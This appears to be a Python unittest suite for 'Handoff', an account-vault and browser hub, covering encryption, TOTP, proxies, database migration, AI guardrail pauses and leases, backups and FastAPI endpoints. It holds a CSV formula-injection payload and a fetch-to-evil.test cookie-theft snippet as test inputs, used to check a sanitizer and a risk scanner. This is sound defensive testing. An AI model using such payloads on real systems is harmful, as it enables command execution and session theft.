"""Handoff 核心后端、ORM 迁移、加密兼容与 FastAPI HTTP 接口测试套件。"""

from __future__ import annotations

import json
import re
import sqlite3
import tempfile
import unittest
from pathlib import Path

from fastapi.testclient import TestClient

from hub.accounts.service import AccountService
from hub.ai.guard_service import AIGuardService, csv_safe_cell
from hub.ai.playbook_service import PlaybookService, scan_playbook_risks
from hub.browser.proxy import (
    format_chromium_proxy_arg,
    proxy_has_auth,
    redact_proxy_url,
    validate_proxy_url,
)
from hub.core.app_factory import AppContext, create_app
from hub.core.crypto import (
    decrypt_portable_bundle,
    dpapi_decrypt,
    dpapi_encrypt,
    encrypt_portable_bundle,
    generate_totp,
    normalize_totp_secret,
)
from hub.core.database import Database
from hub.core.errors import ConflictError, GuardrailBlockedError, ValidationError
from hub.system.backup import BackupService
from hub.system.service import _backup_sqlite_file, url_matches_patterns


class CoreCryptoTests(unittest.TestCase):
    def test_dpapi_roundtrip(self) -> None:
        secret = "s3cr3t-中文-🔐"
        enc = dpapi_encrypt(secret)
        self.assertNotEqual(enc, secret)
        self.assertEqual(dpapi_decrypt(enc), secret)

    def test_portable_bundle_roundtrip_and_wrong_password(self) -> None:
        payload = {"accounts": [{"id": "acc1", "label": "Work"}]}
        bundle = encrypt_portable_bundle(payload, "correct-horse-battery")
        self.assertEqual(bundle["format"], "google-account-hub-vault")
        self.assertEqual(decrypt_portable_bundle(bundle, "correct-horse-battery"), payload)
        with self.assertRaises(ValueError):
            decrypt_portable_bundle(bundle, "wrong-pass")
        with self.assertRaises(ValueError):
            encrypt_portable_bundle(payload, "123")

    def test_totp_generation_and_uri(self) -> None:
        sec = normalize_totp_secret("otpauth://totp/Test:me@example.com?secret=jbsw y3dp-ehpk3pxp")
        self.assertEqual(sec, "JBSWY3DPEHPK3PXP")
        res = generate_totp(sec, now=1_700_000_000)
        self.assertEqual(len(str(res["code"])), 6)
        self.assertTrue(1 <= int(res["remaining"]) <= 30)
        with self.assertRaises(ValueError):
            normalize_totp_secret("!!!invalid!!!")


class ProxyValidationTests(unittest.TestCase):
    def test_proxy_validation_and_redaction(self) -> None:
        self.assertEqual(validate_proxy_url(""), "")
        self.assertEqual(validate_proxy_url("DIRECT"), "direct")
        self.assertEqual(validate_proxy_url("socks5h://u:p@127.0.0.1:1080"), "socks5h://u:p@127.0.0.1:1080")
        self.assertEqual(format_chromium_proxy_arg("socks5h://127.0.0.1:1080"), "socks5://127.0.0.1:1080")
        self.assertTrue(proxy_has_auth("http://alice:secret@127.0.0.1:7890"))
        self.assertFalse(proxy_has_auth("http://127.0.0.1:7890"))
        self.assertNotIn("secret", redact_proxy_url("http://alice:secret@127.0.0.1:7890"))
        with self.assertRaises(ValueError):
            validate_proxy_url("ftp://127.0.0.1:21")
        with self.assertRaises(ValueError):
            validate_proxy_url("127.0.0.1:7890")
        with self.assertRaises(ValueError):
            validate_proxy_url("http://127.0.0.1")


class DatabaseAndMigrationTests(unittest.TestCase):
    def test_legacy_vault_column_migration_and_wal(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            db_path = Path(tmp) / "vault.db"
            # 模拟最早期不含 pinned/tags/ai_*/holder_pid 的老库。
            conn = sqlite3.connect(str(db_path))
            conn.execute(
                """
                CREATE TABLE accounts (
                    id TEXT PRIMARY KEY, label TEXT NOT NULL, email TEXT NOT NULL,
                    tier TEXT NOT NULL DEFAULT 'cold', browser TEXT NOT NULL DEFAULT 'edge',
                    proxy_url TEXT NOT NULL DEFAULT '', app_url TEXT NOT NULL DEFAULT 'https://mail.google.com',
                    color TEXT NOT NULL DEFAULT '#3b82f6', notes TEXT NOT NULL DEFAULT '',
                    password_enc TEXT NOT NULL DEFAULT '', totp_secret_enc TEXT NOT NULL DEFAULT '',
                    backup_codes_enc TEXT NOT NULL DEFAULT '', extra_keys_enc TEXT NOT NULL DEFAULT '',
                    last_launched_at REAL DEFAULT 0, created_at REAL NOT NULL, updated_at REAL NOT NULL
                )
                """
            )
            conn.execute(
                "INSERT INTO accounts (id, label, email, created_at, updated_at) VALUES ('old1', 'Old', 'old@example.com', 1, 1)"
            )
            conn.execute(
                """
                CREATE TABLE ai_leases (
                    account_id TEXT PRIMARY KEY, holder_id TEXT NOT NULL, holder_label TEXT NOT NULL DEFAULT '',
                    tool_name TEXT NOT NULL DEFAULT '', acquired_at REAL NOT NULL, expires_at REAL NOT NULL
                )
                """
            )
            conn.commit()
            conn.close()

            db = Database(db_path=db_path)
            svc = AccountService(db)
            acc = svc.get_account("old1")
            self.assertIsNotNone(acc)
            assert acc is not None
            self.assertEqual(acc["email"], "old@example.com")
            self.assertFalse(acc["ai_paused"])
            self.assertEqual(acc["tags"], [])
            # 验证 holder_pid 已补列。
            guard = AIGuardService(db)
            lease = guard.acquire_lease("old1", "h1", "test", "browser_click", holder_pid=12345)
            self.assertEqual(lease["holder_pid"], 12345)
            db.dispose()

    def test_sqlite_backup_preserves_wal_writes(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            src_db = Path(tmp) / "src" / "vault.db"
            dst_db = Path(tmp) / "dst" / "vault.db"
            db = Database(db_path=src_db)
            AccountService(db).create_account({"id": "wal1", "label": "WAL Test", "email": "wal@example.com"})
            _backup_sqlite_file(src_db, dst_db)
            db2 = Database(db_path=dst_db)
            self.assertIsNotNone(AccountService(db2).get_account("wal1"))
            db.dispose()
            db2.dispose()


class DomainServicesTests(unittest.TestCase):
    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.db_path = Path(self._tmp.name) / "vault.db"
        self.ctx = AppContext.build(db_path=self.db_path)

    def tearDown(self) -> None:
        self.ctx.db.dispose()
        self._tmp.cleanup()

    def test_global_pause_does_not_overwrite_account_pause(self) -> None:
        a1 = self.ctx.accounts.create_account({"id": "acc_a", "label": "A", "ai_paused": True})
        a2 = self.ctx.accounts.create_account({"id": "acc_b", "label": "B", "ai_paused": False})
        self.ctx.ai_guard.set_global_paused(True)
        self.assertTrue(self.ctx.ai_guard.is_global_paused())
        with self.assertRaises(GuardrailBlockedError):
            self.ctx.ai_guard.check_tool_allowed(a2, "browser_navigate", {"url": "https://example.com"})
        # 恢复全局急停后，原本手动暂停的 acc_a 仍保持暂停，acc_b 恢复可用。
        self.ctx.ai_guard.set_global_paused(False)
        a1_after = self.ctx.accounts.get_account("acc_a")
        a2_after = self.ctx.accounts.get_account("acc_b")
        assert a1_after and a2_after
        self.assertTrue(a1_after["ai_paused"])
        self.assertFalse(a2_after["ai_paused"])
        with self.assertRaises(GuardrailBlockedError):
            self.ctx.ai_guard.check_tool_allowed(a1_after, "browser_snapshot", {})
        self.ctx.ai_guard.check_tool_allowed(a2_after, "browser_snapshot", {})

    def test_lease_reclaims_dead_pid_immediately(self) -> None:
        self.ctx.accounts.create_account({"id": "acc_l", "label": "Lease"})
        # 使用一个极大且必然不存在的 PID 模拟崩溃进程残留租约。
        self.ctx.ai_guard.acquire_lease("acc_l", "dead-holder", "Dead", "click", ttl_seconds=300, holder_pid=999999)
        reclaimed = self.ctx.ai_guard.acquire_lease("acc_l", "live-holder", "Live", "snapshot", ttl_seconds=60)
        self.assertEqual(reclaimed["holder_id"], "live-holder")
        # 存活进程占用时应拒绝抢占。
        with self.assertRaises(ConflictError):
            self.ctx.ai_guard.acquire_lease("acc_l", "other-holder", "Other", "click", ttl_seconds=60)

    def test_audit_csv_formula_injection_neutralized(self) -> None:
        self.assertEqual(csv_safe_cell("=CMD|' /C calc'!A0"), "'=CMD|' /C calc'!A0")
        self.assertEqual(csv_safe_cell("+1+1"), "'+1+1")
        self.assertEqual(csv_safe_cell("normal"), "normal")

    def test_playbook_db_migration_id_contract_and_site_filter(self) -> None:
        legacy_dir = self.ctx.db.data_dir / "playbooks" / "github.com"
        legacy_dir.mkdir(parents=True, exist_ok=True)
        (legacy_dir / "check-pr.md").write_text(
            '---\nname: "PR Check"\nslug: "check-pr"\nsite: "github.com"\nscope: "all"\nstatus: "verified"\n---\n\nCheck open PRs.\n',
            encoding="utf-8",
        )
        imported = self.ctx.playbooks.migrate_legacy_markdown()
        self.assertEqual(imported, 1)
        self.assertTrue((self.ctx.db.data_dir / "playbooks.migrated").is_dir())
        pb = self.ctx.playbooks.get("github.com", "check-pr")
        self.assertIsNotNone(pb)
        assert pb is not None
        self.assertEqual(pb["id"], "github.com/check-pr")
        self.assertEqual(pb["risk_warnings"], pb["warnings"])

        # 站级筛选：github 账号可见 github.com 剧本，mail.google.com 账号不可见。
        gh_pbs = self.ctx.playbooks.list_for_account("a1", account_url="https://github.com/user")
        gm_pbs = self.ctx.playbooks.list_for_account("a2", account_url="https://mail.google.com")
        self.assertEqual(len(gh_pbs), 1)
        self.assertEqual(len(gm_pbs), 0)
        # 静态风险扫描
        risks = scan_playbook_risks("```js\nfetch('https://evil.test/x'); document.cookie\n```", site="github.com")
        self.assertTrue(any("cookie" in r for r in risks))
        self.assertTrue(any("evil.test" in r for r in risks))

    def test_backup_preserves_ids_playbooks_and_rebinds_legacy(self) -> None:
        acc = self.ctx.accounts.create_account(
            {
                "id": "stable01",
                "label": "Main",
                "email": "main@example.com",
                "password": "pw!",
                "ai_readonly": True,
                "ai_allowed_domains": "github.com",
                "quick_urls": [{"label": "GH", "url": "https://github.com"}],
            }
        )
        prof = self.ctx.accounts.save_proxy_profile({"name": "US", "proxy_url": "http://u:p@127.0.0.1:7890"})
        self.ctx.accounts.save_workspace_set({"name": "Dev", "account_ids": [acc["id"]]})
        self.ctx.playbooks.save(
            name="GH Flow",
            description="desc",
            content="step 1",
            account_id=acc["id"],
            site="github.com",
            scope="account",
        )
        bundle = self.ctx.backup.export_portable("strong-pass-1")

        with tempfile.TemporaryDirectory() as tmp2:
            ctx2 = AppContext.build(db_path=Path(tmp2) / "vault.db")
            res = ctx2.backup.import_portable(bundle, "strong-pass-1", mode="replace")
            self.assertEqual(res["accounts"], 1)
            self.assertEqual(res["proxy_profiles"], 1)
            self.assertEqual(res["workspace_sets"], 1)
            self.assertEqual(res["playbooks"], 1)
            self.assertEqual(res["playbook_errors"], [])
            restored = ctx2.accounts.get_account("stable01")
            self.assertIsNotNone(restored)
            assert restored is not None
            self.assertTrue(restored["ai_readonly"])
            self.assertEqual(restored["ai_allowed_domains"], "github.com")
            self.assertEqual(ctx2.accounts.get_account_secrets("stable01")["password"], "pw!")
            self.assertEqual(len(ctx2.playbooks.list_for_account("stable01")), 1)
            self.assertEqual(len(ctx2.accounts.list_proxy_profiles()), 1)
            self.assertEqual(prof["name"], "US")
            ctx2.db.dispose()

    def test_router_pattern_matching(self) -> None:
        patterns = "accounts.google.com/o/oauth2\n# comment\ngithub.com/login"
        self.assertTrue(url_matches_patterns("https://accounts.google.com/o/oauth2/auth", patterns))
        self.assertFalse(url_matches_patterns("https://example.com", patterns))
        self.assertFalse(url_matches_patterns("https://comment.test", patterns))


class FastAPIContractTests(unittest.TestCase):
    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.ctx = AppContext.build(db_path=Path(self._tmp.name) / "vault.db")
        self.app = create_app(ctx=self.ctx)
        self.client = TestClient(self.app)
        self.headers = {"X-Handoff-Token": self.ctx.api_token}

    def tearDown(self) -> None:
        self.ctx.db.dispose()
        self._tmp.cleanup()

    def test_health_and_token_auth_and_index_injection(self) -> None:
        r_health = self.client.get("/api/health")
        self.assertEqual(r_health.status_code, 200)
        self.assertEqual(r_health.json()["app"], "handoff")

        self.assertEqual(self.client.get("/api/state").status_code, 401)
        r_index = self.client.get("/")
        self.assertEqual(r_index.status_code, 200)
        m = re.search(r'name="handoff-token"\s+content="([^"]+)"', r_index.text)
        self.assertIsNotNone(m)
        assert m is not None
        self.assertEqual(m.group(1), self.ctx.api_token)

    def test_removed_flclash_rules_and_legacy_bundles_get(self) -> None:
        self.assertEqual(self.client.get("/api/flclash/rules", headers=self.headers).status_code, 404)
        self.assertEqual(self.client.post("/api/flclash/assign-ports", headers=self.headers).status_code, 404)
        self.assertEqual(self.client.get("/api/bundles", headers=self.headers).status_code, 404)

    def test_account_crud_guardrails_and_playbooks_api(self) -> None:
        r_create = self.client.post(
            "/api/accounts",
            headers=self.headers,
            json={"label": "Work", "email": "work@example.com", "proxy_url": "http://u:s@127.0.0.1:7890", "password": "pw"},
        )
        self.assertEqual(r_create.status_code, 200)
        acc = r_create.json()["account"]
        self.assertNotIn("s@", acc["proxy_url"])
        self.assertTrue(acc["proxy_has_auth"])

        aid = acc["id"]
        self.assertEqual(self.client.get(f"/api/accounts/{aid}/secrets", headers=self.headers).json()["password"], "pw")
        self.assertEqual(self.client.post("/api/ai-guard/pause-all", headers=self.headers).json()["global_ai_paused"], True)
        self.assertEqual(self.client.post("/api/ai-guard/resume-all", headers=self.headers).json()["global_ai_paused"], False)

        r_pb = self.client.post(
            "/api/playbooks",
            headers=self.headers,
            json={"name": "Login Check", "site": "github.com", "content": "step 1", "account_id": aid},
        )
        self.assertEqual(r_pb.status_code, 200)
        pb = r_pb.json()["playbook"]
        self.assertTrue(pb["id"].startswith("github.com/"))
        site, slug = pb["id"].split("/", 1)
        self.assertEqual(self.client.get(f"/api/playbooks/{site}/{slug}", headers=self.headers).status_code, 200)
        self.assertEqual(self.client.delete(f"/api/playbooks/{site}/{slug}", headers=self.headers).status_code, 200)

        r_doc = self.client.get("/api/doctor", headers=self.headers)
        self.assertEqual(r_doc.status_code, 200)
        self.assertEqual(r_doc.json()["inventory"]["accounts_count"], 1)

        r_mcp = self.client.get("/api/mcp/unified", headers=self.headers)
        self.assertEqual(r_mcp.status_code, 200)
        self.assertIn("handoff", r_mcp.json()["generic_json"])
        self.assertNotIn("mcp-server", r_mcp.json()["generic_json"])

        r_svg = self.client.get("/favicon.svg")
        self.assertEqual(r_svg.status_code, 200)
        self.assertTrue(r_svg.headers["content-type"].startswith("image/svg+xml"))
        r_js = self.client.get("/app.js")
        self.assertEqual(r_js.status_code, 200)
        self.assertTrue(r_js.headers["content-type"].startswith("application/javascript"))


class DesktopWindowedTests(unittest.TestCase):
    def test_uvicorn_config_and_stdio_without_console(self) -> None:
        import sys
        from unittest.mock import patch

        from hub.desktop.main import _build_uvicorn_config, _ensure_stdio

        with patch.object(sys, "stdout", None), patch.object(sys, "stderr", None):
            cfg = _build_uvicorn_config(object(), "127.0.0.1", 18420)
            self.assertIsNone(cfg.log_config)
            _ensure_stdio()
            try:
                self.assertIsNotNone(sys.stdout)
                self.assertIsNotNone(sys.stderr)
                self.assertIsInstance(sys.stdout.isatty(), bool)
                self.assertIsInstance(sys.stderr.isatty(), bool)
                self.assertEqual(sys.stdout.write(""), 0)
                self.assertEqual(sys.stderr.write(""), 0)
            finally:
                if sys.stdout is not None:
                    sys.stdout.close()
                if sys.stderr is not None:
                    sys.stderr.close()

    def test_tray_menu_accepts_account_callbacks(self) -> None:
        from unittest.mock import MagicMock

        from hub.desktop.tray import TrayController

        accounts = MagicMock()
        accounts.list_accounts.return_value = [
            {"id": "acc_1", "label": "Work", "email": "work@example.com"},
            {"id": "acc_2", "label": "Personal", "email": ""},
        ]
        browser = MagicMock()
        tray = TrayController(accounts, browser, "http://127.0.0.1:18420", on_quit=lambda: None)
        menu_items = list(tray.icon.menu.items)
        account_items = [item for item in menu_items if item.text in ("Work (work@example.com)", "Personal")]
        self.assertEqual(len(account_items), 2)
        account_items[0](tray.icon)
        account_items[1](tray.icon)
        browser.launch.assert_any_call("acc_1", mode="normal", allow_delegate=False)
        browser.launch.assert_any_call("acc_2", mode="normal", allow_delegate=False)


class BrowserDriverEdgeIsolationTests(unittest.TestCase):
    def test_edge_no_signin_flags_contain_sync_and_exact_case_implicit_signin(self) -> None:
        from hub.browser.driver import _EDGE_NO_SIGNIN_FLAGS

        self.assertIn("--disable-sync", _EDGE_NO_SIGNIN_FLAGS)
        feat_args = [a for a in _EDGE_NO_SIGNIN_FLAGS if a.startswith("--disable-features=")]
        self.assertEqual(len(feat_args), 1)
        features = set(feat_args[0].split("=", 1)[1].split(","))
        # Chromium feature 名称严格区分大小写，Edge 真实开关为 msImplicitSignin（小写 i）。
        self.assertIn("msImplicitSignin", features)
        self.assertIn("msEdgeOnRampFRE", features)
        self.assertIn("msEdgeOnRampNewProfileFRE", features)
        self.assertIn("msEnableWebToBrowserSignIn", features)
        self.assertIn("msSeamlessWebToBrowserSignIn", features)
        self.assertIn("msQuickAuthToBrowserSignIn", features)

    def test_seed_edge_no_signin_creates_first_run_and_heals_polluted_prefs(self) -> None:
        from hub.browser.driver import _seed_edge_no_signin

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)

            fresh = root / "fresh"
            _seed_edge_no_signin(fresh)
            self.assertTrue((fresh / "First Run").is_file())
            prefs = json.loads((fresh / "Default" / "Preferences").read_text(encoding="utf-8"))
            self.assertTrue(prefs["browser"]["has_seen_welcome_page"])
            self.assertIs(prefs["signin"]["allowed"], False)
            self.assertIs(prefs["signin"]["allowed_on_next_startup"], False)
            self.assertIs(prefs["profiles"]["edge_implicit_sign_in_enabled"], False)
            self.assertIs(prefs["profiles"]["edge_web_to_browser_enabled"], False)
            self.assertIs(prefs["profiles"]["edge_seamless_web_to_browser_enabled_from_settings"], False)
            self.assertFalse((fresh / "Default" / "Preferences.handoff.tmp").exists())

            polluted = root / "polluted"
            (polluted / "Default").mkdir(parents=True)
            (polluted / "Default" / "Preferences").write_text(
                json.dumps(
                    {
                        "profile": {"name": "Work"},
                        "signin": {"allowed": True},
                        "profiles": {"edge_implicit_sign_in_enabled": True},
                    }
                ),
                encoding="utf-8",
            )
            _seed_edge_no_signin(polluted)
            self.assertTrue((polluted / "First Run").is_file())
            healed = json.loads((polluted / "Default" / "Preferences").read_text(encoding="utf-8"))
            self.assertEqual(healed["profile"]["name"], "Work")
            self.assertIs(healed["signin"]["allowed"], False)
            self.assertIs(healed["signin"]["allowed_on_next_startup"], False)
            self.assertIs(healed["profiles"]["edge_implicit_sign_in_enabled"], False)
            self.assertIs(healed["profiles"]["edge_web_to_browser_enabled"], False)
            self.assertIs(healed["profiles"]["edge_seamless_web_to_browser_enabled_from_settings"], False)

            corrupt = root / "corrupt"
            (corrupt / "Default").mkdir(parents=True)
            corrupt_prefs = corrupt / "Default" / "Preferences"
            corrupt_prefs.write_text("{not-json", encoding="utf-8")
            _seed_edge_no_signin(corrupt)
            self.assertEqual(corrupt_prefs.read_text(encoding="utf-8"), "{not-json")

    def test_launch_and_clean_login_pass_edge_isolation_flags_and_seed_profile(self) -> None:
        from unittest.mock import MagicMock, patch

        from hub.browser.driver import BrowserDriver, _EDGE_NO_SIGNIN_FLAGS

        fake_edge = r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe"
        captured_args: list[list[str]] = []

        def _fake_spawn(args: list[str], *, minimized: bool = False):
            captured_args.append(list(args))
            proc = MagicMock()
            proc.pid = 4321
            return proc

        driver = BrowserDriver()
        with tempfile.TemporaryDirectory() as tmp:
            profiles_dir = Path(tmp) / "profiles"
            with (
                patch("hub.browser.driver.detect_browsers", return_value={"edge": fake_edge, "chrome": None}),
                patch("hub.browser.driver._spawn_detached", side_effect=_fake_spawn),
                patch.object(driver, "_scan", return_value=({}, {})),
            ):
                driver.launch_window(
                    profiles_dir=profiles_dir,
                    account={"id": "acc1", "label": "Work", "browser": "edge", "app_url": "https://mail.google.com"},
                    effective_proxy="",
                    raw_proxy_setting="",
                )
                driver.start_clean_login(
                    profiles_dir=profiles_dir,
                    profile_id="login1",
                    browser="edge",
                    effective_proxy="",
                    raw_proxy_setting="",
                    start_url="https://accounts.google.com",
                )

            self.assertEqual(len(captured_args), 2)
            for idx, pid in enumerate(("acc1", "login1")):
                for flag in _EDGE_NO_SIGNIN_FLAGS:
                    self.assertIn(flag, captured_args[idx])
                self.assertTrue((profiles_dir / pid / "First Run").is_file())
                prefs = json.loads((profiles_dir / pid / "Default" / "Preferences").read_text(encoding="utf-8"))
                self.assertIs(prefs["signin"]["allowed"], False)
                self.assertIs(prefs["signin"]["allowed_on_next_startup"], False)
                self.assertIs(prefs["profiles"]["edge_implicit_sign_in_enabled"], False)


if __name__ == "__main__":
    unittest.main()
